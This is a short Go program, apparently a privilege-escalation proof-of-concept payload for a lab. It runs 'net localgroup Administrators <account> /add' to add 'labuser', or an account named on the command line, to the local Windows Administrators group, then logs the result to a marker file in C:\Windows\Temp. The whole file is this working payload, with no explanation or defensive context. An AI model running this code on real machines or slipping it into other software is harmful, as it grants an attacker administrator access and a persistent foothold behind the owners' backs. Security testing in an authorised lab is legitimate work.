package main

import (
	"os"
	"os/exec"
	"strings"
	"time"
)

func main() {
	account := "labuser"
	if len(os.Args) > 1 && !strings.HasPrefix(os.Args[1], "/") {
		account = os.Args[1]
	}

	out, err := exec.Command("net.exe", "localgroup", "Administrators", account, "/add").CombinedOutput()
	result := "lab admin marker at " + time.Now().Format(time.RFC3339) + "\r\n"
	result += "account: " + account + "\r\n"
	result += "command output:\r\n" + string(out) + "\r\n"
	if err != nil {
		result += "error: " + err.Error() + "\r\n"
	}
	_ = os.WriteFile(`C:\Windows\Temp\lab_admin_marker.txt`, []byte(result), 0644)
}